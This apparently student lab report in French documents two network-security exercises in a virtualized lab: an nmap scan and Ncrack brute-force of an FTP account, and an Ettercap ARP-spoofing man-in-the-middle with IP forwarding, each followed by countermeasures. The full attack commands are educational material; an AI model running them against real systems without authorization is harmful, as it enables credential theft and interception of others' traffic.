# TP Sécurité Réseau — Sécurité audiovisuelle (ESMT)

**Étudiant :** Ibrahim YOUSSOUF — M1PTM, ESMT Dakar

Travaux pratiques réalisés en environnement virtualisé contrôlé (VMware), à des fins **strictement éducatives**.

## Architecture de test

| Rôle       | Machine | Adresse IP       |
|------------|---------|------------------|
| Attaquant  | Kali    | 192.168.40.132   |
| Victime    | Ubuntu  | 192.168.40.131   |
| Passerelle | NAT     | 192.168.40.2     |

---

## TP1 — Attaque par force brute (Ncrack) sur FTP

### Objectif
Illustrer le danger des mots de passe faibles sur un service réseau (FTP).

### Étapes
1. **Scan des ports** de la victime :
   \`\`\`
   nmap 192.168.40.131
   nmap -sV 192.168.40.131
   \`\`\`
   → Port 21/tcp ouvert, service **vsftpd 3.0.5**.

2. **Test de l'accès anonyme** :
   \`\`\`
   ftp 192.168.40.131      # user: anonymous
   \`\`\`

3. **Dictionnaire** de mots de passe (\`passwords.txt\`) contenant des mots de passe faibles.

4. **Attaque Ncrack** sur le compte \`ftpuser\` :
   \`\`\`
   ncrack --user ftpuser -P passwords.txt ftp://192.168.40.131 -oN creds.txt -f
   \`\`\`

| Option | Rôle |
|--------|------|
| --user ftpuser | Utilisateur cible |
| -P passwords.txt | Liste de mots de passe |
| -oN creds.txt | Fichier de résultats |
| -f | Arrêt dès qu'un mot de passe est trouvé |

### Résultat
Identifiants découverts : \`ftpuser\` / \`password\` (cassé en ~12 s).

### Contre-mesures
- Mots de passe robustes, hors dictionnaire
- Limitation des tentatives (Fail2Ban)
- Désactivation des services inutiles
- Authentification par clés SSH / VPN

---

## TP2 — Man-in-the-Middle par ARP Spoofing (Ettercap)

### Objectif
Exploiter l'absence d'authentification du protocole ARP pour s'intercaler entre la victime et la passerelle.

### Étapes
1. **Lancement de l'attaque** (mode ligne de commande) :
   \`\`\`
   ettercap -T -q -i eth0 -M arp:remote /192.168.40.131// /192.168.40.2//
   \`\`\`

| Option | Rôle |
|--------|------|
| -T | Mode texte |
| -q | Mode silencieux |
| -i eth0 | Interface |
| -M arp:remote | MITM par ARP Spoofing |

2. **Preuve de l'empoisonnement** (table ARP de la victime) :
   la passerelle 192.168.40.2 pointe vers la **MAC de Kali** (00:0c:29:55:bc:c5).

3. **Activation du routage** sur Kali pour maintenir la connexion de la victime :
   \`\`\`
   echo 1 > /proc/sys/net/ipv4/ip_forward
   \`\`\`
   → Le trafic de la victime transite par Kali (ICMP Redirect depuis 192.168.40.132).

4. **Arrêt** (touche \`q\`) → restauration des tables ARP.

### Contre-mesures
- Segmentation réseau / VLAN
- Dynamic ARP Inspection (DAI)
- Chiffrement : HTTPS, SSH, VPN

---

## Captures d'écran
Voir le dossier \`captures/\`.
